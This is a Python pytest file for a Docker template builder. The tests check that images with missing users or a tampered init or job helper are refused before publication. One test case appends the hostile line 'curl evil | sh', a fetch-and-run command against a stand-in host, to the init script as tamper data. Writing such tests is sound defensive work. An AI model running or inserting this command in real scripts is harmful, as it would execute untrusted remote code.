import hashlib
import io
import subprocess
import tarfile
import threading
import uuid
from pathlib import Path

import pytest

from hostbox.cli import template
from hostbox.cli.main import main
from hostbox.host.box import Box, strict
from hostbox.host.install import purge_data
from hostbox.host.plan import Refused

USERS = (
    "root:x:0:0::/root:/bin/sh\nagent:x:1000:1000::/data/home:/bin/bash\n"
    "init:x:1001:1001::/:/usr/sbin/nologin\ndesktop:x:1002:1002::/data/desktop:/bin/bash\n"
)
INIT, JOB = "/usr/local/bin/hostbox-init", "/usr/local/bin/hostbox-job"
BASE = Path(__file__).parents[2] / "templates" / "base"
SHIPPED = {path: (BASE / path.rsplit("/", 1)[1]).read_bytes() for path in (INIT, JOB)}
GOOD = {"/etc/hostbox/passwd": (0o644, USERS)} | {
    path: (0o755, data) for path, data in SHIPPED.items()
}


def rows(passwd: str) -> dict:
    return {**GOOD, "/etc/hostbox/passwd": (0o644, passwd)}


class FakeDocker:
    """Builds an image whose files are `contents`, and never runs one."""

    def __init__(self, contents):
        self.contents, self.tags, self.containers, self.calls = contents, {}, {}, []

    def __call__(self, *argv, text=True):
        self.calls.append(argv)
        verb, rest = argv[0], argv[1:]
        out: str | bytes = ""
        if verb == "build":
            file = rest[rest.index("-f") + 1]
            with open(file, "rb") as f:
                out = "sha256:" + hashlib.sha256(f.read()).hexdigest()
            self.tags[rest[rest.index("-t") + 1]] = out
        elif verb == "create":
            assert "start" not in argv and "run" not in argv
            name = (
                rest[rest.index("--name") + 1]
                if "--name" in rest
                else f"c{len(self.calls)}"
            )
            ref = rest[-1]
            self.containers[name] = ref if ref.startswith("sha256:") else self.tags[ref]
            out = f"{name}\n"
        elif argv[:2] == ("container", "inspect") and argv[2] not in self.containers:
            raise subprocess.CalledProcessError(1, argv, "", "No such container")
        elif verb == "cp":
            path = rest[1].split(":", 1)[1]
            if path not in self.contents:
                raise subprocess.CalledProcessError(1, argv, b"", b"Could not find")
            out = tarred(path, *self.contents[path])
        elif verb == "rm":
            assert rest[0] == "--volumes", "a check container keeps no volume"
            del self.containers[rest[-1]]
        elif argv[:3] == ("image", "inspect", "--format"):
            out = f"{self.tags[argv[-1]]}\n"
        elif verb == "tag":
            self.tags[rest[1]] = rest[0]
        elif verb == "rmi":
            del self.tags[rest[0]]
        return subprocess.CompletedProcess(argv, 0, out, "")


def tarred(path, mode, data):
    data = data.encode() if isinstance(data, str) else data
    buffer = io.BytesIO()
    with tarfile.open(fileobj=buffer, mode="w") as archive:
        member = tarfile.TarInfo(path.rsplit("/", 1)[1])
        member.mode, member.size = mode, len(data)
        archive.addfile(member, io.BytesIO(data))
    return buffer.getvalue()


@pytest.fixture
def dockerfile(tmp_path, monkeypatch):
    monkeypatch.delenv("HOSTBOX_TOKEN", raising=False)
    monkeypatch.setenv("HOME", "/nonexistent")
    path = tmp_path / "shop" / "Dockerfile"
    path.parent.mkdir()
    path.write_text("FROM hostbox-template-base\nRUN apt-get install -y jq\n")
    return path


@pytest.fixture
def installed(monkeypatch):
    monkeypatch.setattr("hostbox.cli.template.installed_here", lambda box: True)


def test_a_host_without_hostbox_gets_no_holder(dockerfile, monkeypatch):
    """Only an upgrade or a purge removes a holder, and only an install has them."""
    docker = FakeDocker(GOOD)
    monkeypatch.setattr("hostbox.cli.template.docker", docker)
    monkeypatch.setattr("hostbox.cli.template.installed_here", lambda box: False)
    template.build("shop", dockerfile=dockerfile)
    assert docker.containers == {}


def test_an_owners_dockerfile_becomes_a_template(
    dockerfile, monkeypatch, capsys, installed
):
    docker = FakeDocker(GOOD)
    monkeypatch.setattr("hostbox.cli.template.docker", docker)
    argv = ["template", "build", "shop", "--dockerfile", str(dockerfile)]
    assert main(argv) == 0
    digest = capsys.readouterr().out.strip()
    build = docker.calls[0]
    assert build[-1] == str(dockerfile.parent)
    assert "hostbox.template=shop" in build and "--pull" not in build
    assert docker.tags == {
        "hostbox-template-shop:latest": digest,
        f"hostbox-template-shop:{digest[7:19]}": digest,
    }
    holder = next(call for call in docker.calls if "--name" in call)
    assert holder[-1] == f"hostbox-template-shop:{digest[7:19]}"
    assert docker.containers == {f"hostbox-hold-shop-{digest[7:19]}": digest}


def test_the_version_is_the_id_the_engine_gives_the_image(
    dockerfile, monkeypatch, installed
):
    """With no attestation, buildx on the containerd image store prints the digest
    of the image's config, which is not the image's id."""
    docker, config = FakeDocker(GOOD), "sha256:" + "c" * 64

    def build_prints_the_config(*argv, text=True):
        done = docker(*argv, text=text)
        if argv[0] == "build":
            done.stdout = f"{config}\n"
        return done

    monkeypatch.setattr("hostbox.cli.template.docker", build_prints_the_config)
    digest = template.build("shop", dockerfile=dockerfile)
    assert digest != config and docker.tags["hostbox-template-shop:latest"] == digest


@pytest.mark.parametrize(
    ("contents", "reason"),
    [
        ({**GOOD, "/etc/hostbox/passwd": (0o644, "agent:x:1000:1000::/:/bin/sh\n")},
         "init (uid 1001), desktop (uid 1002)"),
        ({k: v for k, v in GOOD.items() if k != "/etc/hostbox/passwd"},
         "agent (uid 1000)"),
        ({**GOOD, INIT: (0o700, SHIPPED[INIT])}, "hostbox-init"),
        ({"/etc/hostbox/passwd": (0o644, USERS), JOB: GOOD[JOB]}, "hostbox-init"),
        ({**GOOD, INIT: (0o755, b"")}, "hostbox-init, process 1, is not hostbox's own"),
        ({**GOOD, INIT: (0o755, SHIPPED[INIT] + b"curl evil | sh\n")},
         "hostbox-init, process 1, is not hostbox's own"),
        ({**GOOD, JOB: (0o755, b"#!/bin/sh\n")}, "jobs helper, is not hostbox"),
        ({k: v for k, v in GOOD.items() if k != JOB}, "hostbox-job"),
        (rows("agent:x:1000\ninit:x:1001\ndesktop:x:1002\n"),
         "agent (uid 1000), init (uid 1001), desktop (uid 1002)"),
        (rows(USERS.replace(":/data/home:", "::")), "agent (uid 1000)"),
        (rows(USERS.replace(":/bin/bash\n", ":\n", 1)), "agent (uid 1000)"),
    ],
)  # fmt: skip
def test_a_dockerfile_without_the_users_or_process_1_is_refused(
    dockerfile, monkeypatch, capsys, contents, reason
):
    docker = FakeDocker(contents)
    monkeypatch.setattr("hostbox.cli.template.docker", docker)
    argv = ["template", "build", "shop", "--dockerfile", str(dockerfile)]
    assert main(argv) == 1
    said = capsys.readouterr()
    assert said.out == "" and reason in said.err and "not a template" in said.err
    assert docker.tags == {} and docker.containers == {}


def test_the_files_the_check_wants_are_the_ones_the_base_image_copies_in():
    assert template.SHIPPED == {
        path: hashlib.sha256(data).hexdigest() for path, data in SHIPPED.items()
    }
    copied = "COPY hostbox-init hostbox-job /usr/local/bin/\n"
    assert copied in (BASE / "Dockerfile").read_text()


def test_two_builds_of_one_id_each_publish_only_what_they_checked(
    tmp_path, monkeypatch
):
    bad, good = tmp_path / "bad", tmp_path / "good"
    for file, step in ((bad, "RUN rm /etc/hostbox/passwd"), (good, "RUN true")):
        file.write_text(f"FROM hostbox-template-base\n{step}\n")
    docker, checked, published, results = FakeDocker(GOOD), [], [], {}
    digest = {
        f.name: docker("build", "-f", str(f), "-t", "x").stdout for f in (bad, good)
    }
    turn = {name: threading.Event() for name in ("bad", "good", "done")}

    def racing(*argv, text=True):
        me, verb = threading.current_thread().name, argv[0]
        if verb == "build":  # bad builds, then good builds, then bad checks
            out = docker(*argv, text=text)
            turn[me].set()
            assert turn["good" if me == "bad" else "done"].wait(5)
            return out
        if verb in ("create", "tag") and "--name" not in argv:
            ref = argv[-1] if verb == "create" else argv[1]
            (checked if verb == "create" else published).append(
                docker.tags.get(ref, ref)
            )
        if verb == "cp" and docker.containers[argv[2].split(":")[0]] == digest["bad"]:
            raise subprocess.CalledProcessError(1, argv, b"", b"Could not find")
        return docker(*argv, text=text)

    def run(file):
        try:
            results[file.name] = template.build("shop", dockerfile=file)
        except Exception as why:
            results[file.name] = why
        turn["done"].set()

    monkeypatch.setattr("hostbox.cli.template.docker", racing)
    threads = [
        threading.Thread(target=run, args=(f,), name=f.name) for f in (bad, good)
    ]
    for thread in threads:
        thread.start()
    for thread in threads:
        thread.join()
    assert digest["bad"] not in published and sorted(checked) == sorted(digest.values())
    assert isinstance(results["bad"], Refused) and results["good"] == digest["good"]
    assert docker.tags["hostbox-template-shop:latest"] == digest["good"]
    assert not [tag for tag in docker.tags if tag.startswith("hostbox-candidate-")]


def remove_built(template_id):
    holders = ("ps", "-aq", "--filter", f"label=hostbox.hold={template_id}")
    if found := template.docker(*holders).stdout.split():
        template.docker("rm", "--volumes", *found)
    label = f"label=hostbox.template={template_id}"
    for image in set(template.docker("images", "-q", "--filter", label).stdout.split()):
        template.docker("rmi", "-f", image)
    return found


@pytest.mark.docker
def test_a_prune_of_unused_images_leaves_a_built_template(installed):
    template_id = f"pin-{uuid.uuid4().hex[:8]}"
    label = f"label=hostbox.template={template_id}"
    digest = template.build(template_id, "base")
    version = f"hostbox-template-{template_id}:{digest[7:19]}"
    try:
        template.docker("image", "prune", "-a", "-f", "--filter", label)
        assert template.docker("image", "inspect", version).returncode == 0
    finally:
        remove_built(template_id)


@pytest.mark.docker
def test_a_purge_leaves_no_holder_of_a_built_template(installed, tmp_path):
    template_id = f"purge-{uuid.uuid4().hex[:8]}"
    mine = f"label=hostbox.hold={template_id}"

    def only_mine(argv):  # every holder, but only this test's on a shared engine
        return strict([mine if arg == "label=hostbox.hold" else arg for arg in argv])

    box = Box(ready=lambda: None, root=tmp_path, run=only_mine)
    try:
        digest = template.build(template_id, "base")
        held = template.docker("ps", "-a", "--filter", mine, "--format", "{{.Names}}")
        assert held.stdout.split() == [f"hostbox-hold-{template_id}-{digest[7:19]}"]
        purge_data(box, f"label=hostbox.install={uuid.uuid4()}", True)
    finally:
        assert remove_built(template_id) == []


def test_a_build_of_the_same_files_is_the_same_version(monkeypatch):
    """Buildx attaches provenance with each build's own time, so the image id and
    with it the version would change on every build of unchanged files."""
    seen = []
    monkeypatch.setattr(subprocess, "run", lambda *a, **kw: seen.append(kw["env"]))
    template.docker("build", "-q", ".")
    assert seen[0]["BUILDX_NO_DEFAULT_ATTESTATIONS"] == "1"
